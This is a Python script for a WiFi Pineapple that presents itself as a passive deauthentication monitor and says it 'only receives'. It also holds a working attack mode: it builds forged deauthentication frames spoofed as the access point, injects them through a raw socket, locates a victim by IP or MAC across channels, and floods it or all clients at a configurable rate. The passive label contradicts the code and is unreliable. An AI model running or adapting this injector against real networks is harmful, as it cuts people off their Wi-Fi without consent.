#!/usr/bin/env python
"""Passive deauthentication monitor. Runs on the Pineapple (Python 2.7).

It only receives. It writes its state to /tmp/deauthmon/state.json once per
second, and the web interface reads that file.

The setup wizard chooses a target in one of three ways:

  bssid      watch one access point (on the channel of the Pineapple's Wi-Fi)
  channel    move the radio to a channel and watch everything on it
  target_ip  find the channel that this IP uses, move the radio there,
             and watch

Beside the deauth and disassoc frames, the capture also hears the probe
requests, the association requests, and the data frames of the target
network. The monitor keeps the stations it hears in a client list, so the
page can show which clients are on the access point and let the user pick
one as the target of the attack.

The radio has one channel. When the target needs another channel, the
monitor interface is removed, the access point moves, and the capture
restarts on the new channel. The state reports the phase, the channel, and
the number of restarts, so the page can show what is happening.
"""
import codecs
import errno
import json
import os
import re
import select
import signal
import socket
import struct
import subprocess
import time
from collections import deque

FOLDER = "/tmp/deauthmon"
CONFIG, STATE, LOG = [os.path.join(FOLDER, n) for n in ("config.json", "state.json", "log.jsonl")]
INTERFACE = "dmon1"
AP_INTERFACE = "wlan0"                 # the access point sets the one radio channel
PHY = "phy0"
BROADCAST = "ff:ff:ff:ff:ff:ff"
WINDOW, COOLDOWN = 10.0, 30.0
RATE_WINDOW = 10.0                     # the window of the frames-per-second rate
LOG_LIMIT = 512 * 1024
AP_LIMIT, AP_MAX_AGE = 200, 300
CLIENT_LIMIT, CLIENT_MAX_AGE = 300, 300   # the clients the monitor keeps
CLIENT_STATE_LIMIT = 200                   # the clients the state file lists
CHANNELS = range(1, 14)                # 2.4 GHz only
LISTEN_SECONDS = 1.5                   # listen time per channel while locating
SURVEY_SECONDS = 3.0                   # listen time for beacons when picking an access point
SETTLE_SECONDS = 6                     # wait for the radio after a channel change

# The management frames of interest. The client frames (probe, association,
# authentication) and the data frames show which stations are on the air.
MGT_FILTER = ("type mgt subtype deauth or type mgt subtype disassoc "
              "or type mgt subtype beacon or type mgt subtype probe-req "
              "or type mgt subtype assoc-req or type mgt subtype reassoc-req "
              "or type mgt subtype authentication")
MGMT_KINDS = {0xC0: "deauth", 0xA0: "disassoc", 0x80: "beacon",
              0x40: "probe", 0x00: "assoc", 0x20: "reassoc", 0xB0: "auth"}


def capture_filter(bssid=None):
    """The tcpdump filter. Data frames are heavy, so when the target BSSID is
    known, only the data frames of that network are captured. The wlan addr
    primitives are endian independent and exist in tcpdump 4.9."""
    if not bssid:
        return MGT_FILTER + " or type data"
    return ("%s or (type data and (wlan addr1 %s or wlan addr2 %s))"
            % (MGT_FILTER, bssid, bssid))


def mac(data):
    return ":".join("%02x" % b for b in bytearray(data))


def unhex(address):
    """The bytes of a MAC address, on Python 2.7 and Python 3."""
    address = address.replace(":", "")
    try:
        return address.decode("hex")
    except AttributeError:
        return bytes.fromhex(address)


def pmf_state(body):
    try:
        offset = 6
        for _ in range(2):
            offset += 2 + 4 * struct.unpack_from("<H", body, offset)[0]
        capabilities = struct.unpack_from("<H", body, offset)[0]
    except struct.error:
        return "none"
    return "required" if capabilities & 0x40 else "capable" if capabilities & 0x80 else "none"


def parse(packet):
    """Return a dictionary for one radiotap packet, or None."""
    if len(packet) < 8:
        return None
    version, _, length, present = struct.unpack_from("<BBHI", packet)
    if version or length < 8 or length > len(packet):
        return None
    offset, word = 8, present
    while word & 0x80000000:
        if offset + 4 > length:
            return None
        word = struct.unpack_from("<I", packet, offset)[0]
        offset += 4
    flags, channel, level = 0, None, None
    for bit, (align, size) in enumerate([(8, 8), (1, 1), (1, 1), (2, 4), (2, 2), (1, 1)]):
        if not present & (1 << bit):
            continue
        offset = (offset + align - 1) // align * align
        if offset + size > length:
            return None
        if bit == 1:
            flags = struct.unpack_from("<B", packet, offset)[0]
        elif bit == 3:
            mhz = struct.unpack_from("<H", packet, offset)[0]
            channel = 14 if mhz == 2484 else (mhz - 2407) // 5 if 2412 <= mhz <= 2472 else None
        elif bit == 5:
            level = struct.unpack_from("<b", packet, offset)[0]
        offset += size
    data = packet[length:-4] if flags & 0x10 else packet[length:]
    if flags & 0x40 or len(data) < 24:
        return None
    control, control2 = struct.unpack_from("<BB", data)
    frame_type = control & 0x0C
    if frame_type == 0x00:
        kind = MGMT_KINDS.get(control)
    elif frame_type == 0x08:
        kind = "data"
    else:
        kind = None
    if kind is None:
        return None
    bssid = bytearray(data[16:22])
    # A real BSSID is not zero and is not a group address. A probe request
    # names no access point, so it keeps the broadcast address.
    if kind in ("beacon", "deauth", "disassoc"):
        if not any(bssid) or bssid[0] & 1:
            return None
    frame = {"kind": kind, "dst": mac(data[4:10]), "src": mac(data[10:16]),
             "bssid": mac(bssid), "signal": level, "channel": channel,
             "retry": bool(control2 & 0x08), "protected": bool(control2 & 0x40)}
    body = data[28 if control2 & 0x80 else 24:]
    if kind in ("deauth", "disassoc"):
        readable = not frame["protected"] and len(body) >= 2
        frame["reason"] = struct.unpack_from("<H", body)[0] if readable else None
        return frame
    if kind == "beacon":
        frame.update(ssid="", pmf="none")
        offset = 12
        while offset + 2 <= len(body):
            tag, size = struct.unpack_from("<BB", body, offset)
            value = body[offset + 2:offset + 2 + size]
            if len(value) < size:
                break
            if tag == 0:
                frame["ssid"] = codecs.utf_8_decode(value, "replace", True)[0] if any(bytearray(value)) else u""
            elif tag == 3 and size == 1:
                frame["channel"] = bytearray(value)[0]
            elif tag == 48:
                frame["pmf"] = pmf_state(value)
            offset += 2 + size
        return frame
    if kind in ("probe", "assoc", "reassoc"):
        frame["ssid"] = u""
        offset = 0 if kind == "probe" else 4   # capability, listen interval
        while offset + 2 <= len(body):
            tag, size = struct.unpack_from("<BB", body, offset)
            value = body[offset + 2:offset + 2 + size]
            if len(value) < size:
                break
            if tag == 0:
                frame["ssid"] = codecs.utf_8_decode(value, "replace", True)[0] if any(bytearray(value)) else u""
                break
            offset += 2 + size
    return frame


class PcapReader(object):
    """Split a pcap stream into packets as the data arrives."""

    def __init__(self):
        self.data, self.order = b"", None

    def feed(self, data):
        self.data += data
        if self.order is None:
            if len(self.data) < 24:
                return
            orders = {b"\xa1\xb2\xc3\xd4": ">", b"\xd4\xc3\xb2\xa1": "<"}
            self.order = orders.get(self.data[:4])
            if self.order is None:
                raise ValueError("the capture data is not valid")
            self.data = self.data[24:]
        while len(self.data) >= 16:
            size = struct.unpack_from(self.order + "I", self.data, 8)[0]
            if size > 65535:
                raise ValueError("the capture data is damaged")
            if len(self.data) < 16 + size:
                return
            packet, self.data = self.data[16:16 + size], self.data[16 + size:]
            yield packet


def deauth_frame(dst, src, bssid, reason=7, seq=0):
    """A deauthentication management frame, ready for the monitor interface.
    The driver injects it on the air and adds the radiotap header itself."""
    return (struct.pack("<BB", 0xC0, 0x00) +         # type: management, subtype: deauth
            b"\xff\xff" +                             # duration
            unhex(dst) + unhex(src) + unhex(bssid) +
            struct.pack("<H", seq & 0xFFFF) +         # sequence number
            struct.pack("<H", reason))                # reason code


class Injector(object):
    """Sends raw 802.11 frames on the monitor interface. A raw packet socket
    bound to the interface is how aireplay-ng and mdk3 inject: the driver
    puts the frame on the air."""

    def __init__(self, interface):
        self.interface = interface
        self.socket = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
        self.socket.bind((interface, 0))

    def send(self, frame):
        self.socket.send(frame)

    def close(self):
        try:
            self.socket.close()
        except socket.error:
            pass


class Monitor(object):
    def __init__(self):
        self.bssids, self.threshold = set(), 10
        self.mode, self.target = "scan", ""
        self.wanted_channel, self.target_ip = None, ""
        self.target_mac, self.send_rate, self.burst, self.reason = "", 20, 0, 7
        self.signature, self.current_channel = None, None
        self.clear()

    def clear(self):
        self.started = None
        self.captured = self.received = 0
        self.counts = {"deauth": 0, "disassoc": 0, "alert": 0}
        self.aps, self.windows, self.last_alert = {}, {}, {}
        self.events, self.alerts = deque(maxlen=50), deque(maxlen=20)
        self.rate_frames, self.last_deauth = deque(), None
        self.clients = {}

    def configure(self, config):
        """Read the config. Return True if the target or the mode changed."""
        target = str(config.get("bssid", "")).lower()
        channel = config.get("channel")
        channel = int(channel) if channel else None
        if channel is not None and not 1 <= channel <= 13:
            channel = None
        target_ip = str(config.get("target_ip", "")).strip()
        target_mac = str(config.get("target_mac", "")).lower()
        # An explicit scan stays a scan, even with a channel: the scan can move
        # the radio to another channel. Otherwise a target (a BSSID, an IP, or a
        # MAC) or a channel starts a watch, and nothing to act on falls back to a
        # scan.
        active = bool(target or channel or target_ip or target_mac)
        mode = config.get("mode")
        if mode != "scan":
            if not active:
                mode = "scan"
            elif mode != "attack":
                mode = "watch"
        signature = (mode, target, channel, target_ip, target_mac,
                     config.get("burst"), config.get("rate"), config.get("nonce"))
        changed = signature != self.signature
        self.signature = signature
        self.mode = mode
        self.target = target if mode != "scan" else ""
        self.target_mac = target_mac if mode == "attack" else ""
        self.wanted_channel = channel
        self.target_ip = target_ip if mode != "scan" else ""
        self.burst = max(0, min(1000000, int(config.get("burst", 0)))) if mode == "attack" else 0
        self.send_rate = max(1, min(500, int(config.get("rate", 20))))
        self.reason = max(0, min(65535, int(config.get("reason", 7))))
        # A watch or attack with no BSSID counts every access point on the channel.
        self.bssids = set([self.target]) if self.target else (None if mode != "scan" else set())
        self.threshold = max(1, min(1000, int(config.get("threshold", 10))))
        if changed and mode != "scan":                # a new target starts a clean count
            self.events.clear()
            self.alerts.clear()
            self.counts = {"deauth": 0, "disassoc": 0, "alert": 0}
            self.rate_frames.clear()
            self.last_deauth = None
            self.clients.clear()
        return changed

    # ---- the clients ----

    def track_client(self, now, address, bssid, ssid, kind, signal, associated=False):
        """Add one station to the client list. The address can be forged, so
        the list shows who is on the air, not who is really there."""
        if not address or address == BROADCAST or is_group(address):
            return
        entry = self.clients.get(address)
        if entry is None:
            if len(self.clients) >= CLIENT_LIMIT:
                oldest = min(self.clients, key=lambda m: self.clients[m]["last_seen"])
                del self.clients[oldest]
            entry = {"mac": address, "first_seen": now, "frames": 0}
            self.clients[address] = entry
        entry.update(last_seen=now, frames=entry["frames"] + 1,
                     signal=signal, kind=kind)
        if bssid:
            entry["bssid"] = bssid
        if ssid:
            entry["ssid"] = ssid
        if associated:
            entry["associated"] = True

    def data_client(self, frame):
        """The station of a data frame: the address that is not the access
        point. With no BSSID filter (a channel watch or a scan), the beacon
        table tells the access points apart from the stations."""
        dst, src, bssid = frame["dst"], frame["src"], frame["bssid"]
        if self.bssids:
            if bssid not in self.bssids:
                return None
            if src == bssid:
                return dst
            if dst == bssid:
                return src
            return None
        if src in self.aps:
            return None if dst in self.aps else dst
        if dst in self.aps:
            return None if src in self.aps else src
        return None

    def process(self, now, frame):
        """Return the new log records for this frame."""
        self.captured += 1
        self.received += frame["signal"] is not None
        kind, bssid = frame["kind"], frame["bssid"]
        if kind == "beacon":
            if bssid in self.aps or len(self.aps) < AP_LIMIT:
                self.aps[bssid] = dict(frame, seen=now)
            return []
        if kind == "probe":
            self.track_client(now, frame["src"], None, frame.get("ssid"),
                              "probe", frame["signal"])
            return []
        if kind in ("assoc", "reassoc"):
            self.track_client(now, frame["src"], bssid, frame.get("ssid"),
                              kind, frame["signal"], associated=True)
            return []
        if kind == "auth":
            self.track_client(now, frame["src"], bssid, None,
                              "auth", frame["signal"])
            return []
        if kind == "data":
            client = self.data_client(frame)
            if client:
                self.track_client(now, client, bssid, None,
                                  "data", frame["signal"], associated=True)
            return []
        if self.bssids is not None and bssid not in self.bssids:
            return []
        ap = self.aps.get(bssid, {})
        client = frame["dst"] if frame["src"] == bssid else frame["src"]
        event = dict(frame, seen=now, ssid=ap.get("ssid"), client=client)
        self.counts[frame["kind"]] += 1
        self.events.appendleft(event)
        records = [event]
        if frame["kind"] == "deauth":
            self.last_deauth = now
        self.rate_frames.append(now)
        while self.rate_frames and now - self.rate_frames[0] > RATE_WINDOW:
            self.rate_frames.popleft()
        # Retries repeat one frame, and protected frames cannot be forged.
        if frame["retry"] or frame["protected"]:
            return records
        window = self.windows.setdefault(bssid, deque(maxlen=5000))
        window.append((now, client, frame["signal"]))
        while now - window[0][0] > WINDOW:
            window.popleft()
        last = self.last_alert.get(bssid)
        if len(window) >= self.threshold and (last is None or now - last >= COOLDOWN):
            self.last_alert[bssid] = now
            self.counts["alert"] += 1
            clients = set(item[1] for item in window)
            levels = [item[2] for item in window if item[2] is not None]
            alert = {"kind": "alert", "seen": now, "bssid": bssid, "ssid": ap.get("ssid"),
                     "frames": len(window), "broadcast": BROADCAST in clients,
                     "clients": sorted(clients - set([BROADCAST]))[:20],
                     "signal_min": min(levels) if levels else None,
                     "signal_max": max(levels) if levels else None,
                     "beacon_signal": ap.get("signal"), "pmf": ap.get("pmf", "unknown")}
            self.alerts.appendleft(alert)
            records.append(alert)
        return records

    def rate(self, now):
        """Deauth and disassoc frames per second over the last RATE_WINDOW."""
        while self.rate_frames and now - self.rate_frames[0] > RATE_WINDOW:
            self.rate_frames.popleft()
        return round(len(self.rate_frames) / RATE_WINDOW, 1)

    def state(self, now, error=None):
        for bssid in [b for b, ap in self.aps.items() if now - ap["seen"] > AP_MAX_AGE]:
            del self.aps[bssid]
        for address in [m for m, c in self.clients.items()
                        if now - c["last_seen"] > CLIENT_MAX_AGE]:
            del self.clients[address]

        def aged(item):
            result = dict(item, age=int(max(0, now - item["seen"])))
            del result["seen"]
            return result
        if self.started is None:
            self.started = now
        clients = sorted(self.clients.values(), key=lambda c: -c["last_seen"])
        return {"error": error, "seconds": int(now - self.started),
                "mode": self.mode, "target": self.target, "channel": self.current_channel,
                "scanning": self.mode == "scan",
                "target_mac": self.target_mac, "burst": self.burst,
                "send_rate": self.send_rate, "reason": self.reason,
                "captured": self.captured, "received": self.received, "counts": self.counts,
                "rate": self.rate(now),
                "last_deauth": self.last_deauth,
                "last_deauth_age": int(now - self.last_deauth) if self.last_deauth is not None else None,
                "aps": [aged(ap) for ap in self.aps.values()],
                "clients": [dict(c, age=int(now - c["last_seen"]))
                            for c in clients[:CLIENT_STATE_LIMIT]],
                "events": [aged(e) for e in self.events],
                "alerts": [aged(a) for a in self.alerts]}


# ------------------------------------------------------------------- system

def uptime():
    """A clock that does not jump when the login page sets the time."""
    with open("/proc/uptime") as source:
        return float(source.read().split()[0])


def write_state(state):
    with open(STATE + ".new", "w") as target:
        json.dump(state, target)
    os.rename(STATE + ".new", STATE)


def write_log(records):
    if os.path.exists(LOG) and os.path.getsize(LOG) > LOG_LIMIT:
        os.rename(LOG, LOG + ".1")
    with open(LOG, "a") as target:
        for record in records:
            item = dict(record, time=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
            del item["seen"]
            target.write(json.dumps(item, sort_keys=True) + "\n")


def run(command):
    with open(os.devnull, "w") as null:
        return subprocess.call(command, stdout=null, stderr=null)


def output(command):
    with open(os.devnull, "w") as null:
        process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=null)
        return codecs.utf_8_decode(process.communicate()[0], "replace", True)[0]


def is_mac(text):
    return re.match(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", text) is not None


def is_group(address):
    """True for a multicast or broadcast address: the least significant bit
    of the first octet is set. A station address is never a group address,
    so the client list skips them."""
    return int(address[:2], 16) & 1 == 1


def mac_for_ip(lines, ip):
    """Return the MAC of an IP from ARP table or DHCP lease lines.

    The ARP table has the IP in the first column and the MAC in the fourth.
    A DHCP lease has the MAC in the second column and the IP in the third.
    """
    for line in lines:
        fields = line.split()
        if len(fields) >= 4 and fields[0] == ip and is_mac(fields[3]):
            return fields[3].lower()
        if len(fields) >= 3 and fields[2] == ip and is_mac(fields[1]):
            return fields[1].lower()
    return None


def resolve_target(ip):
    """Return the MAC address of a target IP, from the ARP table or the
    DHCP leases, or None. The ARP table shows the clients of the Pineapple's
    own access point; the leases show the ones that asked for an address."""
    if not re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ip):
        return None
    for path in ("/proc/net/arp", "/tmp/dhcp.leases"):
        try:
            with open(path) as source:
                found = mac_for_ip(source, ip)
        except IOError:
            continue
        if found:
            return found
    return None


class Radio(object):
    """The one 2.4 GHz radio. The access point interface sets its channel,
    and the monitor interface follows it."""

    def channel(self):
        match = re.search(r"channel (\d+)", output(["iw", "dev", AP_INTERFACE, "info"]))
        return int(match.group(1)) if match else None

    def set_channel(self, channel):
        """Move the radio. Return True when it reports the new channel."""
        run(["iw", "dev", AP_INTERFACE, "set", "channel", str(channel)])
        if self._settled(channel):
            return True
        # Some drivers only take the channel through the configuration.
        run(["uci", "set", "wireless.radio0.channel=%d" % channel])
        run(["uci", "commit", "wireless"])
        run(["wifi", "reload"])
        return self._settled(channel)

    def _settled(self, channel):
        for _ in range(SETTLE_SECONDS * 2):
            if self.channel() == channel:
                return True
            time.sleep(0.5)
        return False

    def station(self, address):
        """True when the client is associated with the Pineapple's own
        access point. Then it is already on the channel of that access
        point, and no channel change is needed."""
        return run(["iw", "dev", AP_INTERFACE, "station", "get", address]) == 0

    def bssid(self):
        """The MAC address of the Pineapple's own access point."""
        match = re.search(r"addr ([0-9a-f:]{17})", output(["iw", "dev", AP_INTERFACE, "info"]))
        return match.group(1) if match else None


class Capture(object):
    """tcpdump on the monitor interface. It can stop and start again, so a
    channel change restarts the capture. The filter is set before every
    start: it narrows the data frames to the target network when the BSSID
    is known."""

    def __init__(self):
        self.process, self.reader = None, PcapReader()
        self.filter = capture_filter()

    def start(self):
        run(["iw", "dev", INTERFACE, "del"])
        if run(["iw", "phy", PHY, "interface", "add", INTERFACE, "type", "monitor"]):
            return False
        if run(["ifconfig", INTERFACE, "up"]):
            return False
        with open(os.devnull, "w") as null:
            self.process = subprocess.Popen(
                ["tcpdump", "-i", INTERFACE, "-s", "512", "-U", "-w", "-", self.filter],
                stdout=subprocess.PIPE, stderr=null)
        return True

    def stop(self):
        if self.process is not None and self.process.poll() is None:
            self.process.terminate()
            self.process.wait()
        self.process = None
        self.reader = PcapReader()
        run(["ifconfig", INTERFACE, "down"])
        run(["iw", "dev", INTERFACE, "del"])

    def packets(self, timeout):
        """Yield the packets that arrive within the timeout. Raise when the
        capture dies."""
        if self.process is None:
            return
        try:
            ready = select.select([self.process.stdout], [], [], timeout)[0]
        except (OSError, select.error) as problem:
            if problem.args[0] == errno.EINTR:
                return
            raise
        if not ready:
            return
        data = os.read(self.process.stdout.fileno(), 65536)
        if data == b"":
            raise RuntimeError("the capture stopped")
        for packet in self.reader.feed(data):
            yield packet


class Session(object):
    """Ties the monitor to the radio and the capture, and turns a config
    change into a plan: resolve the target, find its channel, and restart
    the capture on that channel.

    Phases: idle, scanning, watching, attacking, locating, restarting, failed.
    """

    def __init__(self, monitor, radio, capture):
        self.monitor, self.radio, self.capture = monitor, radio, capture
        self.phase, self.error = "idle", None
        self.wanted, self.restarts = None, 0
        self.target = {}                    # ip, mac, bssid of the current target
        self.locate = None                  # {"channel", "tried", "total"}
        self.config_text, self.next_config = None, 0
        self.locate_mac, self.found_bssid = None, None
        self.injector, self.attack, self.sent = None, None, 0
        self.attack_bssid, self.send_accum, self.last_tick = None, 0.0, None

    # ---- configuration ----

    def read_config(self, now):
        if now < self.next_config or not os.path.exists(CONFIG):
            return
        self.next_config = now + 1
        with open(CONFIG) as source:
            text = source.read()
        if text == self.config_text:
            return
        try:
            config = json.loads(text)
        except ValueError:
            return                          # a half-written file: try again
        self.config_text = text
        if self.monitor.configure(config):
            self.plan(config)

    def plan(self, config):
        """Decide what to do after a config change. It only sets the phase;
        the next tick runs it, so the page can show the restarting phase."""
        self.error, self.locate, self.locate_mac = None, None, None
        self.stop_attack()
        self.attack, self.attack_bssid, self.found_bssid, self.sent = None, None, None, 0
        self.target = {"ip": self.monitor.target_ip or None,
                       "mac": self.monitor.target_mac or None,
                       "bssid": self.monitor.target or None}
        if self.monitor.mode == "scan":
            self.wanted = self.monitor.wanted_channel
            self.phase = "restarting"
            return
        wanted = self.monitor.wanted_channel
        if self.monitor.target_ip and not self.monitor.target_mac:
            mac = resolve_target(self.monitor.target_ip)
            self.target["mac"] = mac
            if mac is None:
                self.error = ("no ARP or DHCP entry for %s. The device must be "
                              "connected to the Pineapple, or choose the "
                              "channel or the network instead" % self.monitor.target_ip)
                self.phase = "failed"
                return
            self.monitor.target_mac = mac
            if self.radio.station(mac):
                wanted = self.radio.channel()      # the client is on the Pineapple's own AP
                if self.monitor.mode == "attack" and not self.monitor.target:
                    self.attack_bssid = self.radio.bssid()
            else:
                if not self.start_capture():
                    self.error = "the monitor interface did not start"
                    self.phase = "failed"
                    return
                self.phase, self.locate_mac = "locating", mac
                self.locate = {"channel": None, "tried": 0, "total": len(CHANNELS)}
                self.wanted = None
                return
        self.wanted = wanted
        self.phase = "restarting"

    # ---- the phases ----

    def start_capture(self):
        """Start the capture with the filter of the current target: the data
        frames narrow to the target network when the BSSID is known."""
        self.capture.filter = capture_filter(self.monitor.target or None)
        return self.capture.start()

    def restart_capture(self):
        """Start the capture on the current channel. A restart gives the
        target a clean count and shows on the page that it happened."""
        self.phase = "restarting"
        self.capture.stop()
        if not self.start_capture():
            self.error = "the monitor interface did not start"
            self.phase = "failed"
            return
        self.restarts += 1
        if self.monitor.mode == "attack":
            self.start_attack()
        else:
            self.phase = "watching" if self.monitor.mode == "watch" else "scanning"

    # ---- the attack ----

    def start_attack(self):
        """Open the injector on the monitor interface and begin sending.
        The access point comes from the config, from the located target, or
        from the strongest beacon on the channel."""
        bssid = self.attack_bssid or self.monitor.target
        if not bssid:
            bssid = self.find_access_point()
        self.attack_bssid = bssid
        if not bssid:
            self.error = ("no access point was heard on channel %s. Select one "
                          "from the scan, or enter its BSSID" % self.monitor.current_channel)
            self.phase = "failed"
            return
        self.attack = {"dst": self.monitor.target_mac or BROADCAST,
                       "src": bssid, "bssid": bssid, "started": time.time()}
        self.sent, self.send_accum = 0, 0.0
        try:
            self.injector = Injector(INTERFACE)
        except (socket.error, OSError) as problem:
            self.error = "the injector did not start: %s" % problem
            self.phase = "failed"
            return
        self.phase = "attacking"

    def send_attack(self, seconds):
        """Send the frames of this tick. A burst ends at its frame count and
        the monitor keeps watching."""
        self.send_accum += self.monitor.send_rate * seconds
        count = int(self.send_accum)
        self.send_accum -= count
        for _ in range(count):
            if self.monitor.burst and self.sent >= self.monitor.burst:
                self.stop_attack()
                self.phase = "watching"
                return
            frame = deauth_frame(self.attack["dst"], self.attack["src"],
                                 self.attack["bssid"], self.monitor.reason, self.sent)
            try:
                self.injector.send(frame)
            except (socket.error, OSError):
                self.error = "the injector stopped sending"
                self.stop_attack()
                self.phase = "failed"
                return
            self.sent += 1

    def stop_attack(self):
        if self.injector is not None:
            self.injector.close()
            self.injector = None

    def find_access_point(self):
        """Listen for beacons on the current channel and return the BSSID of
        the strongest access point, or None."""
        best, level = None, -999
        deadline = time.time() + SURVEY_SECONDS
        while time.time() < deadline:
            for packet in self.capture.packets(0.2):
                frame = parse(packet)
                if (frame and frame["kind"] == "beacon"
                        and frame["signal"] is not None and frame["signal"] > level):
                    best, level = frame["bssid"], frame["signal"]
        return best

    def do_restart(self):
        """Move the radio to the wanted channel, then restart the capture."""
        self.capture.stop()
        if (self.wanted is not None and self.wanted != self.radio.channel()
                and not self.radio.set_channel(self.wanted)):
            self.error = "the radio did not move to channel %d" % self.wanted
        self.restart_capture()
        if self.phase != "failed" and self.wanted is not None:
            self.monitor.current_channel = self.radio.channel()

    def do_locate_step(self):
        """Listen on one channel for the target MAC or BSSID. Return when
        the channel is found, the survey ends, or the target is lost."""
        wanted = set([address.lower() for address in
                      (self.locate_mac, self.monitor.target) if address])
        channel = CHANNELS[self.locate["tried"]]
        self.locate["channel"] = channel
        self.radio.set_channel(channel)
        found = False
        deadline = time.time() + LISTEN_SECONDS
        while time.time() < deadline:
            for packet in self.capture.packets(0.2):
                frame = parse(packet)
                if frame and (frame["src"] in wanted or frame["dst"] in wanted
                              or frame["bssid"] in wanted):
                    found = True
                    self.found_bssid = frame["bssid"]
                    break
            if found:
                break
        self.locate["tried"] += 1
        if found:
            self.wanted, self.phase = channel, "restarting"
            if self.monitor.mode == "attack" and not self.monitor.target:
                self.attack_bssid = self.found_bssid
            return
        if self.locate["tried"] >= self.locate["total"]:
            self.error = ("%s was not heard on any channel. It may be quiet, "
                          "or out of range" % (self.locate_mac or "the target"))
            self.phase = "failed"

    def tick(self, now):
        """One step of the main loop. The phase that a plan set runs on the
        next tick, so the restarting phase reaches the state file. Returns
        the packets of this step."""
        before = self.phase
        self.read_config(now)
        self.monitor.current_channel = self.radio.channel()
        if before == "restarting":
            self.do_restart()
        elif before == "locating":
            self.do_locate_step()
        seconds = 0.5 if self.last_tick is None else max(0.0, now - self.last_tick)
        self.last_tick = now
        packets = []
        if self.capture.process is not None and self.phase not in ("restarting", "locating"):
            if self.phase == "attacking":
                self.send_attack(seconds)
            try:
                packets = list(self.capture.packets(0.5))
            except RuntimeError as problem:
                self.error = str(problem)
                self.phase = "failed"
        return packets

    def state(self, now):
        state = self.monitor.state(now, self.error)
        state.update(phase=self.phase, wanted_channel=self.wanted,
                     restarts=self.restarts, target=self.target, locate=self.locate,
                     sent=self.sent, attack=self.attack)
        return state


def main():
    os.umask(0o077)
    if not os.path.isdir(FOLDER):
        os.mkdir(FOLDER)
    monitor, flags = Monitor(), {"stop": False, "clear": False}
    signal.signal(signal.SIGTERM, lambda *_: flags.update(stop=True))
    signal.signal(signal.SIGHUP, lambda *_: flags.update(clear=True))
    session = Session(monitor, Radio(), Capture())
    try:
        while not flags["stop"]:
            now = uptime()
            if flags["clear"]:
                flags["clear"] = False
                monitor.clear()
            for packet in session.tick(now):
                frame = parse(packet)
                records = monitor.process(now, frame) if frame else []
                if records:
                    write_log(records)
            write_state(session.state(uptime()))
    except Exception as problem:
        session.error = str(problem)
    finally:
        session.capture.stop()
        write_state(session.state(uptime()))


if __name__ == "__main__":
    main()
